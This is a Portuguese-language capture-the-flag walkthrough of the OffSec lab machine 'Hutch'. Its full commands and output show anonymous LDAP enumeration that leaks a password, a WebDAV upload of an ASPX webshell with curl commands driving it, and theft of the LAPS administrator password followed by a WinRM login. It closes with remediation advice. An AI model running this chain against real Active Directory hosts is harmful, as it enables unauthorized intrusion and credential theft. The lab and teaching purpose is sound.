---
tags: [pentest, ctf, writeup, offsec, iis, webdav, ldap, laps, active-directory]
alvo: "192.168.181.122"
hostname: "hutch.offsec"
plataforma: "OffSec Proving Grounds"
servico: "IIS WebDAV + LDAP + LAPS"
cve: ""
nivel: "Intermediate"
status: "rooted"
data: "2026-10-08"
atacante_ip: "192.168.45.167"
---

# Walkthrough — Hutch (192.168.181.122)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `cmdasp.aspx` (webshell uploadada via WebDAV).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração LDAP](#fase-2--enumeração-ldap)
- [Fase 3 — Exploração / Foothold via WebDAV](#fase-3--exploração--foothold-via-webdav)
- [Fase 4 — Escalação via LAPS](#fase-4--escalação-via-laps)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → IIS 10.0 porta 80 com WebDAV + LDAP porta 389
  → ldapsearch anônimo → campo description do usuário fmcsorley vaza senha
    → cadaver WebDAV (fmcsorley:CrabSharkJellyfish192) → upload cmdasp.aspx → RCE
      → ldapsearch autenticado → atributo ms-MCS-AdmPwd (LAPS) → senha do Administrator
        → Evil-WinRM / nxc como Administrator → SYSTEM
```

**Resumo executivo:** A máquina Hutch é um Domain Controller Windows com dois vetores encadeados simples mas realistas. O primeiro é um campo `description` no LDAP que vaza a senha do usuário `fmcsorley` em texto claro — má prática administrativa comum em AD corporativo. Esse usuário tem permissão de escrita no diretório raiz do IIS via WebDAV, permitindo upload de uma webshell ASPX. O segundo vetor é o LAPS (Local Administrator Password Solution): `fmcsorley` tem permissão de leitura sobre o atributo `ms-MCS-AdmPwd` do DC, expondo a senha rotativa do Administrator local — acesso direto como SYSTEM.

---

## Como pensar neste alvo

- **Observação inicial:** nmap revelou um Domain Controller completo (DNS/88/LDAP/SMB/5985) com IIS na porta 80 aceitando métodos WebDAV perigosos (`PUT`, `DELETE`, `COPY`). A combinação AD + WebDAV é o sinal de alerta.
- **Restrição:** não há acesso anônimo ao SMB útil; o usuário encontrado no LDAP não tem WinRM direto.
- **Pergunta ofensiva 1:** "LDAP anônimo retorna atributos de usuário, incluindo `description`?"
- **Hipótese:** campos `description` em AD costumam ser preenchidos por administradores com senhas temporárias — vale checar.
- **Teste → resultado:** `ldapsearch` sem autenticação retornou `description: Password set to CrabSharkJellyfish192 at user's request.` para `fmcsorley`. Hipótese confirmada.
- **Pergunta ofensiva 2:** "Com credencial de usuário de domínio e WebDAV aberto, posso fazer upload de webshell?"
- **Teste → resultado:** `cadaver` autenticado com `fmcsorley:CrabSharkJellyfish192` fez upload de `cmdasp.aspx` com sucesso; `whoami` via webshell retornou `iis apppool\defaultapppool`.
- **Pergunta ofensiva 3:** "LAPS está instalado? `fmcsorley` pode ler `ms-MCS-AdmPwd`?"
- **Teste → resultado:** `ldapsearch` autenticado com filtro `(ms-MCS-AdmPwd=*)` retornou a senha do Administrator. Acesso SYSTEM via WinRM.

---

## Conceitos para iniciante total

### LDAP — Lightweight Directory Access Protocol

- **O que é:** protocolo de consulta a diretórios, como uma "lista telefônica" da rede corporativa. Em ambientes Windows com Active Directory, o LDAP expõe atributos de usuários, grupos, computadores e políticas.
- **Por que o bug existe:** por padrão, o AD permite leitura anônima de muitos atributos. Administradores frequentemente usam o campo `description` de um usuário para anotar informações — inclusive senhas temporárias — sem perceber que qualquer pessoa na rede pode ler esse campo sem autenticar.
- **Efeito prático:** o atacante enumera todos os usuários e seus atributos sem ter nenhuma credencial, encontrando senhas em texto claro em campos de descrição.
- **Analogia:** é como uma lista de ramais de empresa colada na recepção onde alguém escreveu "João — senha: 1234" ao lado do nome.

### WebDAV — Web Distributed Authoring and Versioning

- **O que é:** extensão do HTTP que adiciona métodos como `PUT`, `DELETE`, `COPY`, `MOVE` — transformando um servidor web em um sistema de arquivos remoto.
- **Por que o bug existe:** o IIS foi configurado com WebDAV habilitado e autenticação básica. Se um usuário do domínio tiver permissão de escrita no diretório web, ele pode fazer upload de qualquer arquivo — incluindo uma webshell `.aspx` que o IIS executará como código.
- **Efeito prático:** upload de arquivo `.aspx` malicioso → RCE no contexto do pool de aplicação IIS.
- **Analogia:** é como ter acesso FTP ao servidor web — quem pode escrever pode colocar qualquer programa lá.

### LAPS — Local Administrator Password Solution

- **O que é:** solução da Microsoft que gera e rotaciona automaticamente senhas únicas para a conta Administrator local de cada máquina no domínio. As senhas ficam armazenadas no AD no atributo `ms-MCS-AdmPwd` do objeto de computador.
- **Por que o bug existe:** o LAPS funciona corretamente como produto — o problema é a configuração de ACL. Apenas administradores de domínio deveriam poder ler `ms-MCS-AdmPwd`, mas em ambientes mal configurados usuários comuns recebem essa permissão. Aqui, `fmcsorley` pode ler a senha do DC.
- **Efeito prático:** qualquer usuário com permissão de leitura sobre `ms-MCS-AdmPwd` obtém a senha atual do Administrator local da máquina — acesso completo como SYSTEM.
- **Analogia:** é como um cofre com senha que muda todo dia, mas a combinação de hoje está escrita numa nota acessível a qualquer funcionário.

### WebShell ASPX

- **O que é:** arquivo `.aspx` (ASP.NET) com código que recebe um parâmetro via HTTP e o executa como comando do sistema operacional.
- **Por que o bug existe:** o IIS executa qualquer arquivo `.aspx` válido em seu diretório. Se o atacante consegue fazer upload de um `.aspx` malicioso, o servidor web o processa como código legítimo.
- **Efeito prático:** envio de `?cmd=whoami` via navegador ou curl retorna a saída do comando executado no servidor.

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.181.122` |
| IP do atacante (tun0) | `192.168.45.167` |
| Hostname | `hutch.offsec` → `echo "192.168.181.122 hutch.offsec" \| sudo tee -a /etc/hosts` |
| Ferramentas usadas | `nmap`, `ldapsearch`, `cadaver`, `nxc (netexec)` |
| Wordlists | não necessárias nesta máquina |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.181.122
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host Windows pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
Starting Nmap 7.99 at 2026-10-08 18:55 -0300
Nmap scan report for 192.168.181.122
Host is up (0.14s latency).
Not shown: 65515 filtered tcp ports (no-response)
PORT      STATE SERVICE
53/tcp    open  domain
80/tcp    open  http
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
49666/tcp open  unknown
49668/tcp open  unknown
49673/tcp open  unknown
49674/tcp open  unknown
49676/tcp open  unknown
49692/tcp open  unknown
```

**O que observar:** perfil típico de Domain Controller Windows — DNS (53), Kerberos (88), LDAP (389/3268), SMB (445), WinRM (5985). A porta 80 com HTTP num DC é incomum e merece atenção imediata.

**Decisão tomada:** scan detalhado nas portas de interesse.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389 -sC -sV -oN /tmp/nmap_hutch.txt 192.168.181.122
```

**Saída obtida (trechos relevantes):**

```
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods:
|_  Potentially risky methods: TRACE COPY PROPFIND DELETE MOVE PROPPATCH MKCOL LOCK UNLOCK PUT
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
| http-webdav-scan:
|   Allowed Methods: OPTIONS, TRACE, GET, HEAD, POST, COPY, PROPFIND, DELETE, MOVE, PROPPATCH, MKCOL, LOCK, UNLOCK
|   WebDAV type: Unknown
|   Server Type: Microsoft-IIS/10.0
|_  Public Options: OPTIONS, TRACE, GET, HEAD, POST, PROPFIND, PROPPATCH, MKCOL, PUT, DELETE, COPY, MOVE, LOCK, UNLOCK
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: hutch.offsec, ...)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: HUTCHDC; OS: Windows
```

**O que observar:**
- **IIS com WebDAV e método PUT habilitado** → se algum usuário tiver permissão de escrita, podemos fazer upload de webshell.
- **Domínio `hutch.offsec`** confirmado pelo LDAP → adicionar ao `/etc/hosts`.
- **WinRM (5985)** aberto → se obtivermos credenciais de usuário com acesso, temos shell direto.

**Decisão tomada:** enumerar LDAP anonimamente antes de qualquer coisa — custo zero, retorno potencialmente alto.

---

## Fase 2 — Enumeração LDAP

**Hipótese/Objetivo:** LDAP anônimo pode expor atributos de usuários, incluindo campos `description` com senhas em texto claro.

### Etapa 1 — Scripts nmap LDAP

```bash
nmap -n -sV -Pn --script "ldap* and not brute" -p 389 192.168.181.122
```

**O que observar:** domínio `hutch.offsec` confirmado; acesso anônimo retorna objetos do AD.

### Etapa 2 — ldapsearch para usuários e descrições

```bash
ldapsearch -x -H ldap://192.168.181.122 -b "DC=hutch,DC=offsec" "(objectClass=person)" sAMAccountName description
```

| Flag/parâmetro | O que faz |
|---|---|
| `-x` | Autenticação simples (sem SASL) — permite acesso anônimo |
| `-H ldap://...` | Endereço do servidor LDAP |
| `-b "DC=hutch,DC=offsec"` | Base DN — ponto de partida da busca na árvore do AD |
| `"(objectClass=person)"` | Filtro — retorna só objetos do tipo pessoa (usuários) |
| `sAMAccountName description` | Atributos a retornar — nome de login e campo de descrição |

**Saída obtida (trecho crítico):**

```
# Freddy McSorley, Users, hutch.offsec
description: Password set to CrabSharkJellyfish192 at user's request. Please change on next login.
sAMAccountName: fmcsorley
```

**O que observar:** administrador deixou a senha temporária de `fmcsorley` no campo `description` — credencial em texto claro acessível sem autenticação.

**Credencial obtida:** `fmcsorley : CrabSharkJellyfish192`

**Decisão tomada:** verificar se `fmcsorley` tem acesso WinRM e tentar autenticar no WebDAV.

```bash
nxc winrm 192.168.181.122 -u fmcsorley -p 'CrabSharkJellyfish192'
# Resultado: [-] hutch.offsec\fmcsorley:CrabSharkJellyfish192
```

`fmcsorley` não tem WinRM. Mas tem WebDAV — prosseguir com upload de webshell.

---

## Fase 3 — Exploração / Foothold via WebDAV

**Hipótese/Objetivo:** `fmcsorley` tem permissão de escrita no diretório raiz do IIS via WebDAV → upload de webshell ASPX → RCE.

### Preparação da webshell

```bash
cp /usr/share/webshells/aspx/cmdasp.aspx /tmp/cmdasp.aspx
```

A webshell `cmdasp.aspx` do Kali aceita um parâmetro `txtArg` via POST e executa o comando no servidor, retornando a saída em uma tag `<pre>`.

### Upload via cadaver

`cadaver` é um cliente WebDAV de linha de comando — funciona como um FTP mas sobre HTTP com os métodos WebDAV.

```bash
cadaver http://192.168.181.122
# Username: fmcsorley
# Password: CrabSharkJellyfish192
# dav:/> put cmdasp.aspx
```

Versão não-interativa com `expect`:

```bash
expect -c '
spawn cadaver http://192.168.181.122
expect "Username:"
send "fmcsorley\r"
expect "Password:"
send "CrabSharkJellyfish192\r"
expect "dav:/"
send "put cmdasp.aspx\r"
expect "dav:/"
send "quit\r"
expect eof
'
```

**Saída obtida:**

```
Uploading cmdasp.aspx to `/cmdasp.aspx':
Progress: [=============================>] 100,0% of 1400 bytes succeeded.
```

### Confirmação de RCE

```bash
# Pegar tokens CSRF da página
PAGE=$(curl -s "http://192.168.181.122/cmdasp.aspx")
VS=$(echo "$PAGE" | grep -oP '(?<=__VIEWSTATE" value=")[^"]+')
VG=$(echo "$PAGE" | grep -oP '(?<=__VIEWSTATEGENERATOR" value=")[^"]+')
EV=$(echo "$PAGE" | grep -oP '(?<=__EVENTVALIDATION" value=")[^"]+')

# Executar whoami
curl -s "http://192.168.181.122/cmdasp.aspx" \
  --data-urlencode "__VIEWSTATE=$VS" \
  --data-urlencode "__VIEWSTATEGENERATOR=$VG" \
  --data-urlencode "__EVENTVALIDATION=$EV" \
  --data-urlencode "txtArg=whoami" \
  -d "testing=excute" | grep -oP '(?<=<pre>)[^<]+'
```

**Saída obtida:**

```
iis apppool\defaultapppool
```

**RCE confirmado** como `iis apppool\defaultapppool`.

> **Nota:** tentativas de reverse shell via `msfvenom .exe` e PowerShell encoded foram bloqueadas — o IIS provavelmente tem restrições de saída de rede outbound. Não foi necessário: o LAPS expõe acesso direto como Administrator via WinRM/nxc sem precisar de shell interativo no IIS.

---

## Fase 4 — Escalação via LAPS

**Hipótese/Objetivo:** LAPS está instalado no DC (`C:\Program Files\LAPS`). `fmcsorley` pode ter permissão de leitura sobre o atributo `ms-MCS-AdmPwd` — isso expõe a senha atual do Administrator local.

### Extração da senha LAPS

```bash
ldapsearch -x -H ldap://192.168.181.122 \
  -D 'hutch\fmcsorley' \
  -w 'CrabSharkJellyfish192' \
  -b 'dc=hutch,dc=offsec' \
  "(ms-MCS-AdmPwd=*)" ms-MCS-AdmPwd
```

| Flag/parâmetro | O que faz |
|---|---|
| `-D 'hutch\fmcsorley'` | Autentica como fmcsorley (bind DN) |
| `-w 'CrabSharkJellyfish192'` | Senha para o bind |
| `"(ms-MCS-AdmPwd=*)"` | Filtro — retorna apenas objetos que têm o atributo LAPS preenchido |
| `ms-MCS-AdmPwd` | Atributo LAPS com a senha em texto claro do Administrator local |

**Saída obtida:**

```
# HUTCHDC, Domain Controllers, hutch.offsec
dn: CN=HUTCHDC,OU=Domain Controllers,DC=hutch,DC=offsec
ms-Mcs-AdmPwd: V+7CjK,u%3cm4+
```

**Senha LAPS do Administrator:** `V+7CjK,u%3cm4+`

### Acesso como Administrator

```bash
nxc winrm 192.168.181.122 -u administrator -p 'V+7CjK,u%3cm4+'
```

**Saída obtida:**

```
WINRM  192.168.181.122  5985  HUTCHDC  [+] hutch.offsec\administrator:V+7CjK,u%3cm4+ (Pwn3d!)
```

### Leitura das flags

```bash
nxc winrm 192.168.181.122 -u administrator -p 'V+7CjK,u%3cm4+' \
  -x 'type C:\Users\Administrator\Desktop\proof.txt & type C:\Users\fmcsorley\Desktop\local.txt'
```

**Saída obtida:**

```
9f4dce5c995c4c7dc3c1bcd98daa3b98   ← proof.txt (Administrator)
42fa8487e5e1e3d5d8720054b8593b9c   ← local.txt (fmcsorley)
```

**Flag local.txt:** `42fa8487e5e1e3d5d8720054b8593b9c`

**Flag proof.txt:** `9f4dce5c995c4c7dc3c1bcd98daa3b98`

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `reverse.exe` (msfvenom) não conectou | IIS bloqueia conexões outbound ou AV bloqueou o executável | Abandonado — LAPS dispensou a necessidade de shell interativo |
| PowerShell encoded reverse shell não conectou | Mesma restrição de rede outbound do IIS | Idem — acessou diretamente via WinRM com senha LAPS |
| `fmcsorley` não tem acesso WinRM | Usuário não está no grupo `Remote Management Users` | Usou o perfil apenas para WebDAV e ldapsearch — WinRM só foi necessário com o Administrator |
| `evil-winrm` interativo travou com SIGTERM | Modo interativo em background não funciona bem | Usado `nxc winrm -x` para execução de comando único sem sessão interativa |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Senha em campo `description` do LDAP | Administrador anotou senha temporária em campo legível anonimamente | Nunca usar campos de texto do AD para senhas; usar sistemas de gestão de credenciais (PAM/CyberArk); remover leitura anônima do LDAP (`dsHeuristics`) |
| WebDAV com PUT habilitado para usuários de domínio | IIS configurado com WebDAV e permissões de escrita excessivas para `fmcsorley` | Desabilitar WebDAV se não for necessário; restringir permissões de escrita ao mínimo necessário; bloquear uploads de extensões executáveis (`.aspx`, `.asp`, `.php`) |
| ACL do LAPS permite leitura por usuário comum | `fmcsorley` foi adicionado ao ACL de leitura do atributo `ms-MCS-AdmPwd` do HUTCHDC inadvertidamente | Auditar regularmente as ACLs do AD com BloodHound/PowerView; apenas `DOMAIN\Domain Admins` e grupos específicos de helpdesk devem ler `ms-MCS-AdmPwd` |

---

## Glossário

- **LDAP** — Lightweight Directory Access Protocol; protocolo de consulta à "lista telefônica" corporativa do Active Directory.
- **WebDAV** — Web Distributed Authoring and Versioning; extensão do HTTP com métodos `PUT`/`DELETE` que transforma o servidor web em sistema de arquivos remoto.
- **LAPS** — Local Administrator Password Solution; ferramenta Microsoft que rotaciona automaticamente senhas do Administrator local, armazenando-as no AD como atributo `ms-MCS-AdmPwd`.
- **ms-MCS-AdmPwd** — atributo do AD onde o LAPS armazena a senha atual do Administrator local de cada máquina. Leitura restrita por ACL.
- **WebShell** — arquivo de script (`.aspx`, `.php`, `.jsp`) com código que executa comandos do SO recebidos via HTTP.
- **ASPX** — formato de arquivo ASP.NET executado pelo IIS como código do lado do servidor.
- **cadaver** — cliente WebDAV de linha de comando para Linux; permite `put`/`get`/`delete` sobre WebDAV como se fosse FTP.
- **nxc / netexec** — ferramenta de enumeração e execução remota em ambientes Windows/AD; sucessor do CrackMapExec.
- **WinRM** — Windows Remote Management; serviço que expõe acesso a shell remoto via HTTP (porta 5985) — usado pelo Evil-WinRM e nxc.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **ACL** — Access Control List; lista que define quem pode ler/escrever/modificar um objeto no AD ou sistema de arquivos.
- **Bind DN** — Distinguished Name usado para autenticar no LDAP; formato `domain\user` ou `CN=user,DC=domain,DC=local`.
- **Pool de aplicação IIS** — contexto de execução isolado do IIS; webshells rodam como `iis apppool\<nome>`, conta de baixo privilégio mas com acesso à rede local.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] LDAP anônimo enumerado antes de qualquer ferox/brute-force
- [x] Campo `description` de todos os usuários verificado
- [x] WebDAV testado com credencial obtida antes de qualquer exploit
- [x] Webshell `.aspx` uploadada e RCE confirmado com `whoami`
- [x] LAPS verificado via `ldapsearch` autenticado com `ms-MCS-AdmPwd`
- [x] Acesso como Administrator confirmado via nxc `(Pwn3d!)`
- [x] Flags `local.txt` e `proof.txt` lidas e documentadas
- [x] Artefatos criados salvos em `Artefatos/` (`cmdasp.aspx`)

---

## Cadeia de exploração resumida

```
nmap -p- → 20 portas (DC Windows: 53/88/389/445/5985 + 80 IIS WebDAV)
  → nmap -sC -sV → IIS 10.0, WebDAV PUT habilitado, domínio hutch.offsec
    → ldapsearch anônimo → description de fmcsorley: CrabSharkJellyfish192
      → cadaver WebDAV (fmcsorley:CrabSharkJellyfish192) → PUT cmdasp.aspx
        → curl + webshell → RCE como iis apppool\defaultapppool
          → ldapsearch autenticado → ms-MCS-AdmPwd: V+7CjK,u%3cm4+
            → nxc winrm administrator:V+7CjK,u%3cm4+ → Pwn3d! → flags
```
